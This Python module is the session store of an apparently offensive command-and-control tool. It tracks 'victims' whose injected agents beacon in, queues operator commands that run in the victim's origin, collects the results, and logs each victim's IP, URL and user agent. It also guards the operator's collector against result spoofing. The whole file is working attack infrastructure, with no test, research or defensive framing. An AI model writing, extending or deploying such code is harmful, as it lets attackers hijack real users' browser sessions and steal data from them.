"""In-memory live-session store for the persistent reverse proxy.

Each fired agent is a live SESSION (distinct from the injection token — the
same payload may fire in several victims). Operators enqueue COMMANDS; the
victim's agent polls, runs them in its own origin, and posts RESULTS back.

Kept in memory on purpose: these are live connections, worthless after a
restart. Command/result history for a session lives here only while it's warm.
"""

import secrets
import threading
import time

_LOCK = threading.RLock()
SESSIONS = {}          # sid -> meta
QUEUES = {}            # sid -> [pending cmd, ...]
RESULTS = {}           # cmd_id -> result dict (None until answered)
HISTORY = {}           # sid -> [ {cmd, result} ...]
OWNER = {}             # cmd_id -> sid that the command was issued to

ONLINE_WINDOW = 20     # seconds since last beacon to count as "online"


def touch(sid, token=None, url=None, ip=None, ua=None):
    """Register/refresh a session on each beacon."""
    with _LOCK:
        now = time.time()
        s = SESSIONS.get(sid)
        if not s:
            s = {"sid": sid, "token": token, "url": url, "ip": ip, "ua": ua,
                 "first_seen": now, "last_seen": now, "beacons": 0}
            SESSIONS[sid] = s
            QUEUES[sid] = []
            HISTORY[sid] = []
        s["last_seen"] = now
        s["beacons"] += 1
        if url:
            s["url"] = url
        if ip:
            s["ip"] = ip
        if ua:
            s["ua"] = ua
        return s


def pop_commands(sid):
    with _LOCK:
        q = QUEUES.get(sid, [])
        QUEUES[sid] = []
        return q


def enqueue(sid, cmd):
    """cmd: {type, code?/url?}. Returns an unguessable command id.

    The id is a random token (not a sequential int) and is bound to `sid`, so a
    party on the public collector cannot enumerate ids or answer a command that
    was not issued to their own session."""
    with _LOCK:
        cid = secrets.token_hex(12)
        cmd["id"] = cid
        cmd["ts"] = time.time()
        QUEUES.setdefault(sid, []).append(cmd)
        RESULTS[cid] = None
        OWNER[cid] = sid
        HISTORY.setdefault(sid, []).append({"cmd": cmd, "result": None})
        return cid


def store_result(sid, res):
    """Record a command result. Ignored unless the reporting `sid` actually owns
    the command id — blocks result-spoofing from the public collector."""
    with _LOCK:
        cid = res.get("id")
        if cid not in OWNER or OWNER[cid] != sid:
            return False
        RESULTS[cid] = res
        for h in HISTORY.get(sid, []):
            if h["cmd"]["id"] == cid:
                h["result"] = res
        return True


def get_result(cid):
    with _LOCK:
        return RESULTS.get(cid)


def get_history(sid):
    with _LOCK:
        return list(HISTORY.get(sid, []))


def list_sessions():
    with _LOCK:
        now = time.time()
        out = []
        for s in SESSIONS.values():
            d = dict(s)
            d["online"] = (now - s["last_seen"]) < ONLINE_WINDOW
            d["pending"] = len(QUEUES.get(s["sid"], []))
            out.append(d)
        return sorted(out, key=lambda x: x["last_seen"], reverse=True)
